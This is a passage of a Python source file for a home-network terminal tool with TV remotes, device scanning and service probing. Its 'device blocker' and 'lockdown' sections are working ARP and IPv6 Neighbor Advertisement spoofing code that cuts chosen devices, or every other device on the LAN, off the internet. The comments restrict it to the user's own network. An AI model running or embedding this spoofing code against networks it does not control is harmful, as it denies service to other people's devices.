        self.pairing.send(polo(P_SECRET, pb_bytes(1, digest)))
        reply = pb_parse(self.pairing.recv())
        if (reply.get(2) or [0])[0] != 200:
            self.log(f"The TV rejected the code (status {(reply.get(2) or ['?'])[0]}).", "error")
            return
        self.pairing.close()
        self.pairing = None
        self.mode = "keys"
        self.prompt = "press keys to control the TV (see panel) - Esc to close"
        self.log("Paired! The TV will remember netfuk from now on.", "good")
        self.connect(after_pairing=True)

    def close(self):
        super().close()
        for c in (self.conn, self.pairing):
            if c:
                c.close()


# --------------------------------------------------------------------------
# Entry points used by nettui
# --------------------------------------------------------------------------

REMOTE_PORTS = {6466: AndroidTVRemote, 6467: AndroidTVRemote, 8060: RokuRemote}


def make_remote(app, dev, port):
    return REMOTE_PORTS[port](app, dev, port)

# ==========================================================================
# DEVICE BLOCKER  (was block_device.pl — ARP poisoning in pure stdlib)
#
# Tell one device that *our* MAC is the router's MAC. It keeps sending
# traffic, but the packets land on this computer and go nowhere, so the
# device loses internet until you press Esc (which re-teaches it the
# router's real MAC). Use only on networks and devices you control.
# ==========================================================================

# macOS BPF ioctls: BIOCSETIF (bind to interface), BIOCSHDRCMPLT
_BIOCSETIF     = 0x8020426c
_BIOCSHDRCMPLT = 0x80044275


def _mac_b(mac):
    return bytes(int(p, 16) for p in mac.split(":"))


def _ip_b(ip):
    return bytes(int(p) for p in ip.split("."))


def arp_frame(dst_mac, src_mac, sha, spa, tha, tpa, op=2):
    """A full Ethernet + ARP-reply frame, padded to the 60-byte minimum."""
    eth = dst_mac + src_mac + b"\x08\x06"
    pkt = struct.pack("!HHBBH", 1, 0x0800, 6, 4, op) + sha + spa + tha + tpa
    frame = eth + pkt
    return frame + b"\x00" * max(0, 60 - len(frame))


# --- IPv6 is ARP-immune: it resolves the router with NDP (ICMPv6), not ARP. --
# To cut a dual-stack device off we also forge Neighbor Advertisements that
# claim the IPv6 router's link-local address lives at *our* MAC.

def _ip6_b(addr):
    return socket.inet_pton(socket.AF_INET6, addr)


def _icmp6_checksum(src6, dst6, body):
    pseudo = src6 + dst6 + struct.pack("!I", len(body)) + b"\x00\x00\x00" + bytes([58])
    data = pseudo + body
    if len(data) % 2:
        data += b"\x00"
    total = 0
    for i in range(0, len(data), 2):
        total += (data[i] << 8) | data[i + 1]
    total = (total & 0xffff) + (total >> 16)
    total = (total & 0xffff) + (total >> 16)
    return (~total) & 0xffff


def na_frame(eth_dst, eth_src, src6, dst6, target6, tgt_mac, flags=0xE0):
    """Ethernet + IPv6 + ICMPv6 Neighbor Advertisement — NDP's answer to an
    ARP reply. flags 0xE0 = Router+Solicited+Override, so the victim trusts it."""
    s6, d6 = _ip6_b(src6), _ip6_b(dst6)
    body = bytes([136, 0, 0, 0]) + struct.pack("!I", flags << 24) + _ip6_b(target6)
    body += bytes([2, 1]) + _mac_b(tgt_mac)            # target link-layer address option
    cks = _icmp6_checksum(s6, d6, body)
    body = body[:2] + struct.pack("!H", cks) + body[4:]
    ip6 = struct.pack("!IHBB", 0x60000000, len(body), 58, 255) + s6 + d6
    frame = eth_dst + eth_src + b"\x86\xdd" + ip6 + body
    return frame + b"\x00" * max(0, 60 - len(frame))


def ipv6_link_local(iface):
    if IS_MAC:
        m = re.search(r"inet6 (fe80::[0-9a-f:]+)%", run(["ifconfig", iface]))
    else:
        m = re.search(r"inet6 (fe80::[0-9a-f:]+)/", run(["ip", "-6", "addr", "show", iface]))
    return m.group(1) if m else None


def ipv6_gateway(iface):
    """The link-local address the default IPv6 route points at, or None."""
    for line in run(["netstat", "-rn", "-f", "inet6"]).splitlines():
        p = line.split()
        if len(p) >= 2 and p[0] == "default" and p[1].lower().startswith("fe80") and iface in line:
            return p[1].split("%")[0]
    return None


def ipv6_neighbors(iface):
    """Read the OS IPv6 neighbour cache -> {ipv6: mac} (zone stripped)."""
    table = {}
    if IS_MAC:
        for line in run(["ndp", "-an"]).splitlines():
            m = re.match(r"(\S+?)(?:%\S+)?\s+([0-9a-f:]+)\s+(\S+)", line, re.I)
            if m and m.group(3) == iface:
                table[m.group(1)] = normalize_mac(m.group(2))
    else:
        for line in run(["ip", "-6", "neigh", "show", "dev", iface]).splitlines():
            m = re.match(r"(\S+)\s+.*lladdr ([0-9a-f:]+)", line, re.I)
            if m:
                table[m.group(1)] = normalize_mac(m.group(2))
    return table


def _order_v6(addrs):
    """Link-local first — that's what NDP delivery wants."""
    ll = [ip for ip in addrs if ip.lower().startswith("fe80")]
    gl = [ip for ip in addrs if not ip.lower().startswith("fe80")]
    return ll + gl


def ipv6_by_mac(iface):
    """One neighbour-cache read, inverted to {mac: [addrs]} (link-local first).
    Lets a caller look up many devices without re-shelling per device."""
    out = {}
    for ip6, mac in ipv6_neighbors(iface).items():
        out.setdefault(mac, []).append(ip6)
    return {mac: _order_v6(addrs) for mac, addrs in out.items()}


def ipv6_addrs_for(iface, mac):
    """Every IPv6 address in the neighbour cache that belongs to one MAC,
    link-local first (that's what NDP delivery wants)."""
    return ipv6_by_mac(iface).get(normalize_mac(mac), [])


def ipv6_solicit(iface):
    """Nudge neighbours into the cache by pinging the all-nodes multicast group."""
    cmd = (["ping6", "-c", "3", f"ff02::1%{iface}"] if IS_MAC
           else ["ping", "-6", "-c", "3", f"ff02::1%{iface}"])
    try:
        subprocess.run(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=8)
    except (OSError, subprocess.TimeoutExpired):
        pass


class ArpSender:
    """Writes raw Ethernet frames: /dev/bpfN on macOS, AF_PACKET on Linux."""

    def __init__(self, iface):
        self.bpf_fd = None
        self.sock = None
        if IS_MAC:
            for n in range(64):
                try:
                    self.bpf_fd = os.open(f"/dev/bpf{n}", os.O_WRONLY)
                    break
                except OSError:
                    continue
            if self.bpf_fd is None:
                raise OSError("no free /dev/bpf device (try sudo)")
            ifreq = struct.pack("<16s", iface.encode()[:15].ljust(16, b"\0")) + b"\0" * 16
            fcntl.ioctl(self.bpf_fd, _BIOCSETIF, ifreq)
            fcntl.ioctl(self.bpf_fd, _BIOCSHDRCMPLT, struct.pack("<I", 1))
        else:
            self.sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0806))
            self.sock.bind((iface, 0))

    def send(self, frame):
        if self.bpf_fd is not None:
            os.write(self.bpf_fd, frame)
        elif self.sock:
            self.sock.send(frame)

    def close(self):
        if self.bpf_fd is not None:
            os.close(self.bpf_fd)
            self.bpf_fd = None
        if self.sock:
            self.sock.close()
            self.sock = None


class BlockSession(Session):
    """A running block: forged ARP replies every 2s; close() heals it."""

    name = "device block"

    def __init__(self, app, dev):
        super().__init__(app, dev, 0)
        self.iface = app.iface or local_network()[0]
        self.gw_ip = self.gw_mac = self.my_mac = None
        self.sender = None
        self.blocked = False
        self.my6 = self.gw6 = None
        self.victim6 = []
        self._heal6 = []
        self.prompt = "device blocked — Esc to unblock and go back"
        self.state = "starting..."

    def start(self):
        self.state = "looking up the router..."
        self.log(f"Blocking {self.ip} ({self.dev.get('mac') or 'no MAC yet'})", "info")
        self.run_bg(self._loop)

    def panel(self):
        rows = [(f"Target : {self.ip}  ({self.app.ref(self.dev)})", "info")]
        if self.gw_ip:
            rows.append((f"Router : {self.gw_ip} at {self.gw_mac}", "info"))
            rows.append((f"Us     : {self.my_mac} on {self.iface}", "info"))
            if self.gw6:
                v6 = f"spoofing {len(self.victim6)} address(es)" if self.victim6 else "no address found"
                rows.append((f"IPv6   : router {self.gw6} — device {v6}", "info"))
        rows += [("", "info"),
                 ("We answer this device when it asks for the router's MAC, so its", "dim"),
                 ("packets arrive here instead of the router and go nowhere. Esc hands", "dim"),
                 ("it back to the real router (takes a few seconds to recover).", "dim"),
                 ("", "info")]
        rows.append((self.state, "good" if self.blocked else "warn"))
        return rows

    def hints(self):
        return ["Esc unblock", ":scan rescan while blocked", ":ping <device> probe it"]

    def _loop(self):
        try:
            iface, my_ip, my_mac, network, gateway = local_network()
        except SystemExit as e:
            self.state = str(e)
            self.log(self.state, "error")
            return
        if not gateway:
            self.state = "no default gateway found"
            self.log(self.state, "error")
            return
        if not my_mac or not self.dev.get("mac"):
            self.state = "missing MAC address (ours or the device's) — rescan first"
            self.log(self.state, "error")
            return
        arp = arp_table(iface, network)
        gw_mac = arp.get(gateway)
        if not gw_mac:                       # make sure the router is in the ARP cache
            ping(gateway)
            time.sleep(1)
            gw_mac = arp_table(iface, network).get(gateway)
        if not gw_mac:
            self.state = f"couldn't learn the router's MAC ({gateway})"
            self.log(self.state, "error")
            return
        self.gw_ip, self.gw_mac, self.my_mac, self.iface = gateway, gw_mac, my_mac, iface
        try:
            self.sender = ArpSender(iface)
        except OSError as e:
            self.sender = None
            self.state = f"couldn't send raw frames: {e}"
            self.log(self.state + " — blocking needs root: sudo python3 netfuk.py", "error")
            return
        victim, me = _mac_b(self.dev["mac"]), _mac_b(my_mac)
        spoof = arp_frame(victim, me, me, _ip_b(gateway), victim, _ip_b(self.ip))
        self.log(f"Pretending to be {gateway} ({gw_mac}) to {self.ip}...", "good")
        na_frames = []
        self.gw6 = ipv6_gateway(iface)
        if self.gw6:
            self.my6 = ipv6_link_local(iface)
            ipv6_solicit(iface)
            self.victim6 = ipv6_addrs_for(iface, self.dev["mac"])
            gw6_mac = ipv6_neighbors(iface).get(self.gw6, gw_mac)
            for v in self.victim6:
                na_frames.append(na_frame(victim, me, self.gw6, v, self.gw6, my_mac))
                self._heal6.append(na_frame(victim, _mac_b(gw6_mac), self.gw6, v, self.gw6, gw6_mac))
            if self.victim6:
                self.log(f"IPv6 in use — also claiming router {self.gw6} for "
                         f"{len(self.victim6)} of the device's address(es)", "good")
            else:
                self.log(f"IPv6 in use ({self.gw6}) but this device's IPv6 address "
                         f"is unknown — blocking IPv4 only", "warn")
        beats = 0
        try:
            while not self.closed:
                self.sender.send(spoof)
                for f in na_frames:
                    self.sender.send(f)
                self.blocked = True
                beats += 1
                if beats % 15 == 1:
                    self.state = f"blocking — ARP sent {time.strftime('%H:%M:%S')} (every 2s)"
                time.sleep(2)
        finally:
            self.sender.close()
            self.sender = None

    def close(self):
        if self.closed or not (self.gw_mac and self.my_mac):
            self.closed = True
            return
        self.closed = True
        try:
            sender = self.sender or ArpSender(self.iface)
        except OSError:
            return                            # best effort; the cache expires alone
        try:
            victim, router = _mac_b(self.dev["mac"]), _mac_b(self.gw_mac)
            heal = arp_frame(victim, router, router, _ip_b(self.gw_ip), victim, _ip_b(self.ip))
            for _ in range(3):                # re-teach the device the real router
                sender.send(heal)
                for f in self._heal6:         # ...and the real IPv6 router
                    sender.send(f)
                time.sleep(0.3)
        except OSError:
            pass
        finally:
            if self.sender:
                self.sender.close()


# A /24 tops out near 254 hosts and the scanner caps big subnets to one, so this
# is a generous ceiling: past it we block the first N and leave the rest online,
# rather than spend startup effort on a list that large by accident.
LOCKDOWN_MAX = 256


class BlockAllSession(Session):
    """Network lockdown: forge ARP replies to every device except this
    computer and the router, so only we and the router keep internet.
    close() re-teaches every device the real router. Own network only."""

    name = "network lockdown"

    def __init__(self, app, victims):
        self.app = app
        self.dev = None
        self.port = 0
        self.ip = ""
        self.lines = []
        self.closed = False
        self.victims = victims          # device dicts to cut off
        self.iface = app.iface or local_network()[0]
        self.gw_ip = self.gw_mac = self.my_mac = None
        self.sender = None
        self.blocked = False
        self.gw6 = self.my6 = None
        self._frames = []               # steady-state spoof frames (all victims)
        self._heal = []                 # frames sent on release
        self.active = 0                 # victims actually being blocked
        self.prompt = "network locked down — Esc to release every device"
        self.state = "starting..."

    @property
    def title(self):
        return f"{self.name} - {len(self.victims)} device(s)"

    def start(self):
        self.state = "looking up the router..."
        self.log(f"Lockdown: cutting off {len(self.victims)} device(s) — only this "
                 f"computer and the router keep internet.", "info")
        self.run_bg(self._loop)

    def panel(self):
        rows = [("Scope  : everything except this computer and the router", "info")]
        if self.gw_ip:
            rows.append((f"Router : {self.gw_ip} at {self.gw_mac}  (stays online)", "info"))
            rows.append((f"Us     : {self.my_mac} on {self.iface}  (stays online)", "info"))
            if self.gw6:
                rows.append((f"IPv6   : also claiming router {self.gw6}", "info"))
        rows += [("", "info"),
                 ("Every other device is told our MAC is the router's, so its traffic", "dim"),
                 ("lands here and goes nowhere. Esc re-teaches them all the real", "dim"),
                 ("router (they recover in a few seconds).", "dim"),
                 ("", "info")]
        rows.append((self.state, "good" if self.blocked else "warn"))
        return rows

    def hints(self):
        return ["Esc release all", ":scan rescan while locked down"]

    def _loop(self):
        try:
            iface, my_ip, my_mac, network, gateway = local_network()
        except SystemExit as e:
            self.state = str(e)
            self.log(self.state, "error")
            return
        if not gateway:
            self.state = "no default gateway found"
            self.log(self.state, "error")
            return
        if not my_mac:
            self.state = "missing our own MAC address — rescan first"
            self.log(self.state, "error")
            return
        arp = arp_table(iface, network)
        gw_mac = arp.get(gateway)
        if not gw_mac:                       # make sure the router is in the ARP cache
            ping(gateway)
            time.sleep(1)
            gw_mac = arp_table(iface, network).get(gateway)
        if not gw_mac:
            self.state = f"couldn't learn the router's MAC ({gateway})"
            self.log(self.state, "error")
            return
        self.gw_ip, self.gw_mac, self.my_mac, self.iface = gateway, gw_mac, my_mac, iface
        try:
            self.sender = ArpSender(iface)
        except OSError as e:
            self.sender = None
            self.state = f"couldn't send raw frames: {e}"
            self.log(self.state + " — lockdown needs root: sudo python3 netfuk.py", "error")
            return
        me, router = _mac_b(my_mac), _mac_b(gw_mac)
        self.gw6 = ipv6_gateway(iface)
        gw6_mac, v6map = gw_mac, {}
        if self.gw6:
            self.my6 = ipv6_link_local(iface)
            ipv6_solicit(iface)
            nb = ipv6_neighbors(iface)            # one cache read serves every victim
            gw6_mac = nb.get(self.gw6, gw_mac)
            for ip6, mac in nb.items():           # invert to {mac: [addrs]}
                v6map.setdefault(mac, []).append(ip6)
            v6map = {m: _order_v6(a) for m, a in v6map.items()}
        gw_ipb, gw6_macb = _ip_b(gateway), _mac_b(gw6_mac)
        for d in self.victims:
            mac = d.get("mac")
            if not mac:
                continue
            victim, tpa = _mac_b(mac), _ip_b(d["ip"])
            self._frames.append(arp_frame(victim, me, me, gw_ipb, victim, tpa))
            self._heal.append(arp_frame(victim, router, router, gw_ipb, victim, tpa))
            for v in v6map.get(normalize_mac(mac), ()):
                self._frames.append(na_frame(victim, me, self.gw6, v, self.gw6, my_mac))
                self._heal.append(na_frame(victim, gw6_macb, self.gw6, v, self.gw6, gw6_mac))
            self.active += 1
        if not self._frames:
            self.state = "no blockable devices (all are missing a MAC) — rescan first"
            self.log(self.state, "warn")
            return
        self.log(f"Pretending to be the router ({gateway} / {gw_mac}) to "
                 f"{self.active} device(s), {len(self._frames)} frame(s) per beat...", "good")
        # Hot loop: hoist the bound send method and the frame list into locals so
        # each beat is just tight C-level writes — thousands of frames stay cheap.
        send, frames = self.sender.send, self._frames
        beats = 0
        try:
            while not self.closed:
                for f in frames:
                    send(f)
                self.blocked = True
                beats += 1
                if beats % 15 == 1:
                    self.state = (f"locked down {self.active} device(s) — ARP sent "
                                  f"{time.strftime('%H:%M:%S')} (every 2s)")
                time.sleep(2)
        finally:
            self.sender.close()
            self.sender = None

    def close(self):
        if self.closed or not (self.gw_mac and self.my_mac):
            self.closed = True
            return
        self.closed = True
        try:
            sender = self.sender or ArpSender(self.iface)
        except OSError:
            return                            # best effort; the caches expire alone
        try:
            for _ in range(3):                # re-teach every device the real router
                for f in self._heal:
                    sender.send(f)
                time.sleep(0.3)
        except OSError:
            pass
        finally:
            if self.sender:
                self.sender.close()

# ==========================================================================
# TERMINAL UI  (was nettui.py)
# ==========================================================================

LOGO = """\
███╗   ██╗ █████████╗ █████████╗ █████████╗ ██╗    ██╗ ██╗    ██╗
████╗  ██║ ██╔══════╝ ╚══██╔═══╝ ██╔══════╝ ██║    ██║ ██║   ██╔╝
██╔██╗ ██║ ███████╗      ██║     ███████╗   ██║    ██║ ███████╔╝
██║╚██╗██║ ██╔════╝      ██║     ██╔════╝   ██║    ██║ ██╔═══██╗
██║ ╚████║ █████████╗    ██║     ██║        ╚███████╔╝ ██║    ██╗
╚═╝  ╚═══╝ ╚════════╝    ╚═╝     ╚═╝         ╚══════╝  ╚═╝    ╚═╝
""".splitlines()

LOGO_SMALL = [
    "||    ||  ||||||||  ||||||||  ||||||||  ||    ||  ||    ||",
    "||||  ||  ||           ||     ||        ||    ||  ||  ||",
    "|| || ||  |||||||      ||     |||||||   ||    ||  ||||",
    "||  ||||  ||           ||     ||        ||    ||  ||  ||",
    "||    ||  ||||||||     ||     ||        ||||||||  ||    ||",
]


# --------------------------------------------------------------------------
# Commands
# --------------------------------------------------------------------------

COMMANDS = {
    "scan":    ("scan", "rescan the network"),
    "info":    ("info <device>", "details: open ports, services, model, latency, device type"),
    "label":   ('label <device> "name"', "give a device a friendly name (saved by MAC)"),
    "unlabel": ("unlabel <device>", "remove a device's label"),
    "ping":    ("ping <device>", "ping a device continuously"),
    "remote":  ("remote <device>", "use a TV as a remote control (Android TV / Google TV / Roku)"),
    "block":   ("block <device>", "cut a device off from the internet (ARP spoof, needs sudo)"),
    "unblock": ("unblock", "stop blocking and reconnect the blocked device"),
    "lockdown": ("lockdown", "cut off every device except this one and the router (ARP spoof, needs sudo)"),
    "release": ("release", "end the lockdown and reconnect every device"),
    "open":    ("open <device> [port]", "open the device's web interface in your browser"),
    "copy":    ("copy <device> [ip|mac]", "copy a device's IP (default) or MAC to the clipboard"),
    "filter":  ("filter [text]", "show only devices matching text (no text clears it)"),
    "sort":    ("sort ip|name|vendor|mac", "change the sort order"),
    "watch":   ("watch [seconds|off]", "rescan repeatedly and report devices joining/leaving"),
    "export":  ("export [file.csv|file.json]", "save the device list to a file"),
    "help":    ("help", "show all commands and keys"),
    "quit":    ("quit", "exit"),
}
ALIASES = {"q": "quit", "exit": "quit", "?": "help", "i": "info", "p": "ping",
           "l": "label", "s": "scan", "f": "filter", "rescan": "scan",
           "blockall": "lockdown", "unlockdown": "release", "unlock": "release"}
DEVICE_CMDS = {"info", "label", "unlabel", "ping", "open", "copy", "remote", "block"}
SORT_FIELDS = ["ip", "name", "vendor", "mac"]

# Ports checked by `info`, with what they usually mean on a home network.
PORTS = {
    21: "FTP", 22: "SSH", 23: "Telnet", 53: "DNS", 80: "HTTP (web interface)",
    139: "NetBIOS", 443: "HTTPS (web interface)", 445: "SMB file sharing",
    548: "AFP (Mac file sharing)", 554: "RTSP video stream (camera?)",
    631: "IPP printing", 1400: "Sonos", 1883: "MQTT (smart home)",
    3000: "LG webOS TV / dev server", 3001: "LG webOS TV",
    3389: "Remote Desktop (Windows)", 3689: "DAAP / iTunes sharing",
    5000: "AirPlay / UPnP / Synology", 5001: "Synology DSM",
    5900: "VNC / Screen Sharing", 6466: "Android TV remote", 6467: "Android TV pairing",
    7000: "AirPlay", 8000: "HTTP (alt)", 8001: "Samsung TV API", 8002: "Samsung TV API (TLS)",
    8008: "Google Cast", 8009: "Google Cast", 8060: "Roku remote API",
    8080: "HTTP (alt)", 8443: "HTTPS (alt)", 8883: "MQTT (TLS)", 9100: "Printer (raw)",
    9999: "TP-Link Kasa", 32400: "Plex", 49152: "UPnP",
    55442: "Amazon Echo/Fire TV (device sync, HTTP)",
    55443: "Amazon Echo/Fire TV (device control, HTTPS)",
    55445: "Amazon Echo/Fire TV? (unconfirmed)",
    62078: "Apple device sync (iPhone/iPad)",
}
WEB_PORTS = [80, 8080, 8000, 443, 8443, 5000, 5001]
TXT_KEYS = ["fn", "md", "model", "am", "rpMd", "ty", "product", "usb_MFG", "usb_MDL",
            "manufacturer", "osxvers", "deviceid"]

APPLE_MODELS = [("MacBookAir", "MacBook Air"), ("MacBookPro", "MacBook Pro"), ("MacBook", "MacBook"),
                ("iMac", "iMac"), ("Macmini", "Mac mini"), ("MacPro", "Mac Pro"), ("Mac", "Mac"),
                ("iPhone", "iPhone"), ("iPad", "iPad"), ("AppleTV", "Apple TV"),
                ("AudioAccessory", "HomePod"), ("Watch", "Apple Watch"), ("AirPort", "AirPort base station")]


# --------------------------------------------------------------------------
# Device probes used by `info`
# --------------------------------------------------------------------------

def probe_ping(ip, count=3):
    cmd = ["ping", "-c", str(count), "-q", ip]
    if IS_MAC:
        cmd[1:1] = ["-t", str(count + 2)]
    out = run(cmd)
    m_loss = re.search(r"(\d+) packets transmitted, (\d+) (?:packets )?received", out)
    m_avg = re.search(r"= [\d.]+/([\d.]+)/", out)
    if not m_loss:
        return "no response"
    sent, got = int(m_loss.group(1)), int(m_loss.group(2))
    s = f"{got}/{sent} replies"
    if m_avg:
        s += f", avg {float(m_avg.group(1)):.1f} ms"
    if got == 0:
        s += " (device ignores ping, but it answered ARP so it is on the network)"
    return s


def probe_ports(ip, timeout=1.5):
    def check(port):
        try:
            with socket.create_connection((ip, port), timeout=timeout):
                return port
        except OSError:
            return None
    with cf.ThreadPoolExecutor(max_workers=48) as pool:
        return sorted(p for p in pool.map(check, PORTS) if p)


def probe_http(ip, port):
    scheme = "https" if port in (443, 8443, 5001) else "http"
    url = f"{scheme}://{ip}:{port}/" if port not in (80, 443) else f"{scheme}://{ip}/"
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    try:
        req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0 netscan"})
        with urllib.request.urlopen(req, timeout=2.5, context=ctx) as r:
            server = r.headers.get("Server", "")
            body = r.read(65536).decode("utf-8", "replace")
            status = r.status
    except urllib.error.HTTPError as e:
        server, body, status = e.headers.get("Server", "") if e.headers else "", "", e.code
    except Exception:
        return None
    title = re.search(r"<title[^>]*>(.*?)</title>", body, re.I | re.S)
    title = re.sub(r"\s+", " ", title.group(1)).strip()[:80] if title else ""
    return {"url": url, "status": status, "server": server, "title": title}


def _encode_name(name):
    return b"".join(bytes([len(p)]) + p.encode() for p in name.split(".") if p) + b"\x00"


def _parse_records(data):
    qd, an, nsc, ar = struct.unpack(">HHHH", data[4:12])
    off = 12
    for _ in range(qd):
        _, off = _dns_name(data, off)
        off += 4
    recs = []
    for _ in range(an + nsc + ar):
        name, off = _dns_name(data, off)
        rtype, _, _, rdlen = struct.unpack(">HHIH", data[off:off + 10])
        off += 10
        rd = data[off:off + rdlen]
        val = None
        if rtype == 12:
            val, _ = _dns_name(data, off)
        elif rtype == 16:
            val, i = [], 0
            while i < len(rd):
                ln = rd[i]
                val.append(rd[i + 1:i + 1 + ln].decode("utf-8", "replace"))
                i += 1 + ln
        elif rtype == 33:
            prio, weight, port = struct.unpack(">HHH", rd[:6])
            target, _ = _dns_name(data, off + 6)
            val = (port, target)
        elif rtype == 1 and rdlen == 4:
            val = socket.inet_ntoa(rd)
        recs.append((name, rtype, val))
        off += rdlen
    return recs


def mdns_query(ip, questions, timeout=1.2):
    """Send mDNS questions to one device; return records it answered with."""
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setblocking(False)
    sock.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_TTL, 255)
    recs = []
    try:
        for qname, qtype in questions:
            pkt = struct.pack(">HHHHHH", random.randint(0, 0xFFFF), 0, 1, 0, 0, 0)
            pkt += _encode_name(qname) + struct.pack(">HH", qtype, 1)
            for dest in ((ip, 5353), ("224.0.0.251", 5353)):
                try:
                    sock.sendto(pkt, dest)
                except OSError:
                    pass
        deadline = time.time() + timeout
        while time.time() < deadline:
            r, _, _ = select.select([sock], [], [], max(0, deadline - time.time()))
            if not r:
                break
            try:
                data, src = sock.recvfrom(9000)
                if src[0] == ip:
                    recs.extend(_parse_records(data))
            except (OSError, IndexError, struct.error, UnicodeError):
                continue
    finally:
        sock.close()
    return recs


def probe_mdns(ip):
    recs = mdns_query(ip, [("_services._dns-sd._udp.local", 12)])
    types = {v for n, t, v in recs if t == 12 and n == "_services._dns-sd._udp.local" and v}
    if types:
        recs += mdns_query(ip, [(t, 12) for t in types])
    instances = {v for n, t, v in recs if t == 12 and n in types and v}
    have_txt = {n for n, t, v in recs if t == 16}
    missing = [i for i in instances if i not in have_txt]
    if missing:
        recs += mdns_query(ip, [(i, 16) for i in missing])
    # Apple devices publish a model identifier here
    for inst in list(instances):
        base = inst.split("._")[0]
        recs += mdns_query(ip, [(f"{base}._device-info._tcp.local", 16)], timeout=0.6)
        break

    services = []
    for inst in sorted(instances):
        stype = next((t for t in types if inst.endswith("." + t)), "")
        label = inst[: -len(stype) - 1] if stype else inst
        services.append((stype.replace(".local", ""), label))
    for t in sorted(types):
        if not any(s[0] == t.replace(".local", "") for s in services):
            services.append((t.replace(".local", ""), ""))
    props = {}
    for n, t, v in recs:
        if t == 16 and v:
            for kv in v:
                if "=" in kv:
                    k, val = kv.split("=", 1)
                    if k in TXT_KEYS and val and k not in props:
                        props[k] = val
    return {"services": services, "props": props}


def probe_upnp(ip, timeout=2.0):
    msg = ("M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\nMAN: \"ssdp:discover\"\r\n"
           "MX: 1\r\nST: ssdp:all\r\n\r\n").encode()
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setblocking(False)
    locations, server = [], ""
    try:
        for dest in ((ip, 1900), ("239.255.255.250", 1900)):
            try:
                sock.sendto(msg, dest)
            except OSError:
                pass
        deadline = time.time() + timeout
        while time.time() < deadline:
            r, _, _ = select.select([sock], [], [], max(0, deadline - time.time()))
            if not r:
                break
            try:
                data, src = sock.recvfrom(4096)
            except OSError:
                continue
            if src[0] != ip:
                continue
            text = data.decode("utf-8", "replace")
            loc = re.search(r"^location:\s*(\S+)", text, re.I | re.M)
            srv = re.search(r"^server:\s*(.+)$", text, re.I | re.M)
            if loc and loc.group(1) not in locations:
                locations.append(loc.group(1))
            if srv and not server:
                server = srv.group(1).strip()
    finally:
        sock.close()
    if not locations and not server:
        return None
    info = {"server": server}
    for loc in locations[:3]:
        try:
            with urllib.request.urlopen(loc, timeout=2) as r:
                xml = r.read(200000).decode("utf-8", "replace")
        except Exception:
            continue
        for tag in ("friendlyName", "manufacturer", "modelName", "modelNumber",
                    "modelDescription", "deviceType"):
            m = re.search(rf"<{tag}>(.*?)</{tag}>", xml, re.S)
            if m and tag not in info:
                info[tag] = m.group(1).strip()
        if "friendlyName" in info:
            break
    return info


def friendly_apple_model(model):
    for prefix, name in APPLE_MODELS:
        if model.startswith(prefix):
            return f"{name} ({model})"
    return None


def guess_type(dev, info):
    """Best guess at what kind of device this is, with the evidence used."""
    ports = set(info.get("ports") or [])
    mdns = info.get("mdns") or {}
    stypes = " ".join(s for s, _ in mdns.get("services", []))
    props = mdns.get("props", {})
    upnp = info.get("upnp") or {}
    name = (dev.get("label") or "") + " " + (dev.get("hostname") or "")
    model = props.get("model") or props.get("rpMd") or props.get("am") or ""
    blob = " ".join([name, dev.get("vendor", ""), stypes, model, props.get("md", ""),
                     " ".join(upnp.values())]).lower()

    if dev.get("is_router"):
        return "Router / gateway", "it is your default gateway"
    if dev.get("is_self"):
        return "This computer", ""
    am = friendly_apple_model(model) if model else None
    if am:
        return am, "Apple model identifier from Bonjour"
    up_model = " ".join(x for x in (upnp.get("modelName"), upnp.get("friendlyName")) if x)
    up_model = f" — {up_model}" if up_model else ""
    cast = "_googlecast" in stypes or bool({8008, 8009} & ports)
    if "bravia" in blob or ("sony" in blob and ({6466, 6467} & ports or cast)):
        return f"Sony BRAVIA TV{up_model}", "Sony + Android TV / Cast signals"
    if "roku" in blob or 8060 in ports:
        return f"Roku streaming device / TV{up_model}", "Roku API port or name"
    if "samsung" in blob and {8001, 8002} & ports:
        return f"Samsung Smart TV{up_model}", "Samsung TV API ports"
    if re.search(r"\blg\b|webos", blob) and {3000, 3001} & ports:
        return f"LG webOS TV{up_model}", "webOS ports"
    if {6466, 6467} & ports or "_androidtvremote" in stypes:
        return f"Android / Google TV{up_model}", "Android TV remote service"
    if cast:
        md = props.get("md", "") if "_googlecast" in stypes else ""
        kind = "TV with Google Cast" if re.search(r"\btv\b|bravia", (md + up_model).lower()) else "Google Cast device (Chromecast / Nest speaker / TV)"
        return f"{kind}{' — ' + md if md else up_model}", "advertises Google Cast"
    if "mediarenderer" in blob or re.search(r"\btv\b|television", blob):
        return f"TV / media player{up_model}", "UPnP media renderer or TV in its name"
    if props.get("ty") or props.get("usb_MDL"):
        return f"Printer — {props.get('ty') or props.get('usb_MDL')}", "printer model from Bonjour"
    if re.search(r"_ipp|_printer|_pdl|printer|laserjet|officejet|deskjet", blob) or {631, 9100} & ports:
        return "Printer", "printing services"
    if "sonos" in blob or 1400 in ports:
        return "Sonos speaker", "Sonos port or name"
    if "_amzn" in blob or "amazon" in blob:
        return "Amazon device (Echo / Fire TV / Kindle)", "Amazon vendor or services"
    if "_hap" in stypes:
        return "HomeKit smart-home accessory", "advertises HomeKit"
    if 554 in ports:
        return "Camera / video device", "RTSP stream port open"
    vendor = (dev.get("vendor") or "").lower()
    for pat, kind in ((r"sony visual|bravia", "Sony TV (by vendor)"), (r"\broku", "Roku device (by vendor)"),
                      (r"amazon tech", "Amazon device: Echo / Fire TV / Kindle (by vendor)"),
                      (r"sonos", "Sonos speaker (by vendor)"), (r"nintendo", "Nintendo console (by vendor)"),
                      (r"espressif|tuya|shenzhen", "Smart-home gadget, e.g. plug/bulb/camera (by vendor)"),
                      (r"google", "Google / Nest device (by vendor)"), (r"ring\b", "Ring doorbell/camera (by vendor)"),
                      (r"vizio|hisense|tcl|lg innotek", "Smart TV (by vendor)")):
        if re.search(pat, vendor):
            return kind, "MAC address belongs to this manufacturer"
    if 62078 in ports or "iphone" in blob:
        return "iPhone", "Apple sync port or name"
    if "ipad" in blob:
        return "iPad", "name"
    if re.search(r"macbook|imac|mac-?mini", blob):
        return "Mac", "name"
